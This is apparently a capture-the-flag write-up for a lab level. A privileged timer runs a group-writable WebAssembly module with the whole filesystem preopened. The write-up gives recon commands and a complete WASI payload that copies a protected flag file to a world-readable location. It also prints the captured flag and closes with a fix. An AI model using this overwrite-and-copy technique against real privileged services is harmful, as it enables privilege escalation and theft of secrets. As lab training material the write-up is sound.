# level05 — overwriting a WASM module run by a privileged service

## Flag
viuaaale9huek52boumoomioc

## TL;DR
A timer runs `wasmtime --dir=/ metaverse.wasm` as flag05 every 30s. The `.wasm`
is **group-writable** (group metaverse, which we're in), and `--dir=/` gives the
WASI sandbox access to the **whole filesystem** as flag05. We replace the module
with our own WASI program that copies the flag out.

## Recon — find the module and how it's run
```sh
id                                                # we are in group metaverse
find / -user flag05 2>/dev/null | grep -v -e /proc -e /sys
ls -la /opt/snowcrash/level05/                    # metaverse.wasm is -rw-rw-r-- root metaverse
systemctl cat metaverse.service metaverse.timer   # wasmtime --dir=/ ... as flag05, every 30s
```
Key points:
- `wasmtime` runs the **`.wasm`** binary (the `.wat` next to it is only read-only
  source — editing it changes nothing).
- `--dir=/` preopens `/` into the WASI sandbox, so the module can touch any path,
  with flag05's Unix permissions.
- The `.wasm` is writable by our group → we control what wasmtime executes.

## The vulnerability
Two mistakes combine: (1) an unprivileged group can **overwrite the executable
module**, and (2) the sandbox is handed the **entire filesystem** (`--dir=/`).
Together, we get arbitrary file access as flag05.

## Exploit
Write a WASI module that reads `/home/flag05/.flag` and writes it to a
world-readable file, then compile it **over** the writable `.wasm` with `wat2wasm`
(from wabt, present on the VM). The module is also saved as `payload.wat` in this
folder:
```sh
: > /tmp/flag05.txt && chmod 666 /tmp/flag05.txt
cat > /tmp/payload.wat << 'PAYLOAD'
(module
  (import "wasi_snapshot_preview1" "path_open" (func $path_open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "fd_read"  (func $fd_read  (param i32 i32 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "fd_write" (func $fd_write (param i32 i32 i32 i32) (result i32)))
  (memory (export "memory") 1)
  (data (i32.const 0)  "home/flag05/.flag")     ;; path relative to preopened dir (fd 3 = "/")
  (data (i32.const 32) "tmp/flag05.txt")
  (func $_start (export "_start")
    ;; open the flag for reading (fs_rights_base = FD_READ = 2)
    (drop (call $path_open (i32.const 3) (i32.const 0) (i32.const 0)  (i32.const 17) (i32.const 0) (i64.const 2)  (i64.const 2)  (i32.const 0) (i32.const 64)))
    (i32.store (i32.const 80) (i32.const 256))  ;; iovec.ptr for read buffer
    (i32.store (i32.const 84) (i32.const 1024)) ;; iovec.len
    (drop (call $fd_read  (i32.load (i32.const 64)) (i32.const 80) (i32.const 1) (i32.const 72)))
    ;; open the output for writing (fs_rights_base = FD_WRITE = 64)
    (drop (call $path_open (i32.const 3) (i32.const 0) (i32.const 32) (i32.const 14) (i32.const 0) (i64.const 64) (i64.const 64) (i32.const 0) (i32.const 68)))
    (i32.store (i32.const 88) (i32.const 256))  ;; write from same buffer
    (i32.store (i32.const 92) (i32.load (i32.const 72)))  ;; length actually read
    (drop (call $fd_write (i32.load (i32.const 68)) (i32.const 88) (i32.const 1) (i32.const 76))))
)
PAYLOAD
wat2wasm /tmp/payload.wat -o /opt/snowcrash/level05/metaverse.wasm
sleep 35
cat /tmp/flag05.txt
# -> viuaaale9huek52boumoomioc
```
```sh
ssh level06@localhost -p 4242
```

## Why it works
When the timer fires, wasmtime runs **our** module as flag05 with `/` preopened as
fd 3. `path_open` opens the flag relative to fd 3, `fd_read` loads it into linear
memory, and `fd_write` writes those bytes to `/tmp/flag05.txt`. flag05's rights let
it read its own `.flag`; the world-readable output lets us pick it up.

## WASI gotcha (important for the defense)
`path_open`'s `fs_rights_base` must request **only** rights the preopened dir
actually grants. Asking for an over-broad mask like `0x3FFFFFFF` is refused with
`EACCES` (errno 2) and the open fails silently. We request exactly `FD_READ=2`
for the input and `FD_WRITE=64` for the output — nothing more.

## Likely defense questions
- **Why edit the `.wasm` and not the `.wat`?** wasmtime executes the compiled
  `.wasm`; the `.wat` is just source. Only the `.wasm` is both executed and
  writable by us.
- **What does `--dir=/` change?** It preopens `/` as fd 3 inside the sandbox, so
  the module can reach any path. Without it, the module would have no filesystem
  access and couldn't touch the flag.
- **What is fd 3?** WASI numbers preopened directories starting at fd 3 (0/1/2 are
  stdio). With a single `--dir=/`, fd 3 **is** `/`, so all our paths are relative
  to root (no leading slash).
- **Why the narrow rights mask?** See the gotcha above — an over-broad mask is
  rejected with EACCES, so we request the minimum.

## Security lesson & fix
Never let an unprivileged user overwrite a binary/module a privileged service
runs. And a sandbox is only as safe as its grants: `--dir=/` effectively handed
the whole filesystem to the module with flag05's privileges. Preopen the **minimum
directory** needed (ideally none), and make the module file root-owned and
read-only to everyone else.
